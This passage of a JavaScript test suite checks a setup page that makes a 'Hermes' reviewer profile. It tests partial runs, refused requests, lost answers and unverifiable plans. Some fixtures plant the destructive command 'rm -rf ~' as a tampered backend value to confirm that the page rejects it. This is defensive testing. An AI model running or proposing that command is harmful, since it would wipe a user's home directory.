  assert.equal(setupButton(other, 'Make this profile…'), undefined)
})

test('setup: a profile that was not finished says so with what is left, until the host is asked again', async () => {
  let made = true
  const h = await makeHarness(() => made)
  made = false
  h.queries.setup = h.good(setupFixture({ kept: { reviewer_profile: 'rev1' }, profiles: { reviewer_profile:
    { name: 'rev1', valid: true, exists: false, commands: ['hermes -p default profile create rev1'] } } }))
  h.render('page')
  h.answer(MAKE, () => { made = true; return Promise.resolve(makeMade({ ran: makeCommands.slice(0, 1), left: makeCommands.slice(1), ready: false, detail: 'it stopped' })) })
  await makeOpen(h)
  await makeAsk(h)
  await makeDialog(h).props.onConfirm()
  await setupSettle()
  assert.match(h.text(h.tree()), /Hermes made it, and it cannot review yet: it stopped Not run:/)
  assert.deepEqual(setupCode(h).slice(-3, -1), makeCommands.slice(1))
  assert.equal(setupButton(h, 'Try again'), undefined, 'the profile is there: the rest is for a terminal')
  setupButton(h, 'Check again').props.onClick()
  await setupSettle()
  assert.doesNotMatch(h.text(h.tree()), /cannot review yet/, 'it may be fixed by now, in a terminal')
  const none = await makeHarness()
  none.answer(MAKE, () => Promise.resolve(makeMade({ ran: [], stopped: makeCommands[0], left: makeCommands.slice(1), ready: false, ours: false, detail: 'name taken' })))
  await makeOpen(none)
  await makeAsk(none)
  await makeDialog(none).props.onConfirm()
  await setupSettle()
  assert.match(none.text(none.tree()), /Not finished: name taken/)
  setupButton(none, 'Try again').props.onClick()
  await setupSettle()
  assert.ok(setupButton(none, 'Make this profile…'))
})

test('setup: a command that failed is not called one that was not run, and none is offered to copy for a profile that is not ours', async () => {
  const copies = h => h.flatten(h.tree()).filter(n => n.props?.['aria-label'] === 'Copy the command').length
  const stopped = { ran: makeCommands.slice(0, 1), stopped: makeCommands[1], left: makeCommands.slice(2), ready: false, detail: 'it failed' }
  const said = /it failed Started and failed, and it may have changed something first: hermes -p rev1 config set model\.provider anthropic (Copy )?Not run: hermes -p rev1 config set model\.default opus/
  for (const [answer, first, offered] of [[stopped, /Hermes made it, and it cannot review yet: it failed/, 2],
    [{ ...stopped, ours: false }, /Not finished: it failed/, 0],
    [{ ...stopped, stopped: '', left: makeCommands.slice(1), ours: false }, /Not finished: it failed Not run:/, 0],
    [{ ...stopped, ran: [], stopped: makeCommands[0], left: makeCommands.slice(1), ours: false }, /Not finished: it failed/, 0]]) {
    let made = false
    const h = await makeHarness(() => made)
    h.answer(MAKE, () => { made = true; return Promise.resolve(makeMade(answer)) })
    await makeOpen(h)
    await makeAsk(h)
    await makeDialog(h).props.onConfirm()
    await setupSettle()
    assert.match(h.text(h.tree()), first)
    if (answer.ran.length && answer.stopped) assert.match(h.text(h.tree()), said)
    for (const line of [answer.stopped, ...answer.left]) assert.ok(h.text(h.tree()).includes(line))
    assert.equal(copies(h) - 1, offered, 'the page\'s own start command has a copy button too')
  }
})

test('setup: a refusal says nothing was run, and an answer that never came or is malformed says it is not known', async () => {
  const refusal = new Error('409: {"detail":"the profile or its commands changed since they were shown; look again"}')
  const bad = [makeMade({ name: 'other' }), makeMade({ left: makeCommands }), makeMade({ ran: [] }), makeMade({ detail: '' }),
    makeMade({ ready: 'yes' }), makeMade({ ran: ['rm -rf ~'] }), makeMade({ ours: false }), makeMade({ stopped: makeCommands[2] }),
    makeMade({ ready: false, stopped: 'rm -rf ~' }), makeMade({ ready: false, ours: undefined }),
    makeMade({ ready: false, ran: [], left: makeCommands }), null]
  for (const [answer, says] of [[() => Promise.reject(refusal), /Nothing was run\. the profile or its commands changed/],
    [() => Promise.reject(new Error('timed out ghp_THESECRETVALUE0123456789')), /Whether the profile rev1 was made is not known/],
    [() => Promise.reject(new Error('500: {"detail":"x"}')), /Whether the profile rev1 was made is not known/],
    ...bad.map(value => [() => Promise.resolve(value), /Whether the profile rev1 was made is not known/])]) {
    const h = await makeHarness()
    h.answer(MAKE, answer)
    await makeOpen(h)
    await makeAsk(h)
    await makeDialog(h).props.onConfirm()
    await setupSettle()
    assert.match(h.text(h.tree()), says)
    assert.doesNotMatch(h.text(h.tree()), /THESECRET|Made, and Hermes/)
    assert.equal(makeDialog(h), undefined)
  }
})

test('setup: a choice Hermes no longer lists is refused, and the next click offers the list as it is now', async () => {
  const gone = () => Promise.reject(new Error('400: {"detail":"that provider and model are not in the list"}'))
  const now = ({ body }) => Promise.resolve(makePlan({ ...body, providers: [{ provider: 'anthropic', name: 'Anthropic', models: ['newer'] }] }))
  const choose = h => {
    makeSelect(h, 'Provider for the new profile').props.onChange({ target: { value: 'anthropic' } })
    makeSelect(h, 'Model for the new profile').props.onChange({ target: { value: 'opus' } })
  }
  for (const at of [PLAN, MAKE]) {
    const h = await makeHarness()
    await makeOpen(h)
    choose(h)
    h.answer(at, gone)
    await makeAsk(h)
    if (at === MAKE) { await makeDialog(h).props.onConfirm(); await setupSettle() }
    assert.match(h.text(h.tree()), /Nothing was run: that provider and model are not in the list\. Make it here asks for the list again\./)
    assert.doesNotMatch(h.text(h.tree()), /Whether the profile rev1 was made/)
    assert.equal(makeSelect(h, 'Provider for the new profile'), undefined, 'the list that was wrong is not offered again')
    h.answer(PLAN, now)
    await makeOpen(h)
    assert.equal(makeSelect(h, 'Provider for the new profile').props.value, '')
    makeSelect(h, 'Provider for the new profile').props.onChange({ target: { value: 'anthropic' } })
    assert.deepEqual([...makeSelect(h, 'Model for the new profile').children].map(n => n.props.value), ['', 'newer'])
  }
})

test('setup: an answer that was lost is still said when the profile turns out to be there, until it is dismissed', async () => {
  for (const answer of [() => Promise.reject(new Error('timed out')), () => Promise.reject(new Error('500: {"detail":"x"}')),
    () => Promise.resolve(makeMade({ detail: '' }))]) {
    let made = false
    const h = await makeHarness(() => made)
    h.answer(MAKE, () => { made = true; return answer() })
    await makeOpen(h)
    await makeAsk(h)
    await makeDialog(h).props.onConfirm()
    await setupSettle()
    const said = () => {
      const text = h.text(h.tree())
      assert.match(text, /Hermes has a profile named rev1\./)
      assert.match(text, /The answer about making rev1 could not be read\..*not known whether its model was set or whether it can review/)
      assert.doesNotMatch(text, /Made, and Hermes/)
      assert.ok(setupCode(h).includes('hermes -p rev1 model'))
    }
    said()
    setupButton(h, 'Check again').props.onClick()
    await setupSettle()
    said()
    setupInputs(h)[2].props.onChange({ target: { value: 'rev2' } })
    assert.doesNotMatch(h.text(h.tree()), /the answer about making|the answer could not be read/i, 'it is said of the profile it is about')
    setupInputs(h)[2].props.onChange({ target: { value: 'rev1' } })
    assert.match(h.text(h.tree()), /The answer about making rev1 could not be read/)
    setupButton(h, 'Dismiss').props.onClick()
    assert.doesNotMatch(h.text(h.tree()), /the answer about making|the answer could not be read/i)
  }
})

test('setup: a lost answer outlasts a refused second try, and ends with an answer that says what ran', async () => {
  let there = false
  const h = await makeHarness(() => there)
  const lost = /Whether the profile rev1 was made is not known: the answer could not be read/
  const make = async answer => { h.answer(MAKE, answer); await makeAsk(h); await makeDialog(h).props.onConfirm(); await setupSettle() }
  await makeOpen(h)
  await make(() => Promise.reject(new Error('timed out')))
  assert.match(h.text(h.tree()), lost)
  await make(() => Promise.reject(new Error('409: {"detail":"another profile is being set up"}')))
  assert.match(h.text(h.tree()), /Nothing was run\. another profile is being set up/)
  assert.match(h.text(h.tree()), lost, 'nothing was run this time; the first time is still not known')
  await make(() => Promise.resolve(makeMade({ ran: [], stopped: makeCommands[0], left: makeCommands.slice(1), ready: false, ours: false, detail: 'name taken' })))
  assert.match(h.text(h.tree()), lost)
  setupButton(h, 'Try again').props.onClick()
  await setupSettle()
  // The first one finished meanwhile: the plan finds the profile, and still nobody said what ran.
  const found = await makeHarness(() => there)
  found.answer(MAKE, () => Promise.reject(new Error('timed out')))
  await makeOpen(found)
  await makeAsk(found)
  await makeDialog(found).props.onConfirm()
  await setupSettle()
  found.answer(PLAN, () => { there = true; return Promise.resolve(makePlan({ exists: true, model: 'm', providers: [], commands: [], keys: '', confirmation: '' })) })
  await makeAsk(found)
  await setupSettle()
  assert.match(found.text(found.tree()), /Hermes has a profile named rev1\..*The answer about making rev1 could not be read/)
  there = false
  await make(() => { there = true; return Promise.resolve(makeMade()) })
  assert.match(h.text(h.tree()), /Made, and Hermes says it can review/)
  assert.doesNotMatch(h.text(h.tree()), /the answer about making|the answer could not be read/i)
})

test('setup: a plan that cannot be verified offers nothing to confirm', async () => {
  for (const extra of [{ name: 'other' }, { confirmation: '' }, { commands: [] }, { commands: ['rm -rf ~'] }, { commands: makeCommands },
    { exists: true }, { providers: [{ provider: 'x', name: 'X', models: [] }] }, { providers: null }, { keys: undefined }]) {
    const h = await makeHarness()
    h.answer(PLAN, () => Promise.resolve(makePlan(extra)))
    await makeOpen(h)
    assert.match(h.text(h.tree()), /Hermes was not asked, or did not answer\. Backend response could not be verified\./, JSON.stringify(extra))
    assert.equal(setupButton(h, 'Make this profile…'), undefined)
  }
  const h = await makeHarness()
  h.answer(PLAN, () => Promise.reject(new Error('409: {"detail":"Hermes did not list its providers"}')))
  await makeOpen(h)
  assert.match(h.text(h.tree()), /did not answer\. Hermes did not list its providers/)
  assert.ok(setupButton(h, 'Make it here'), 'and may be asked again')
})
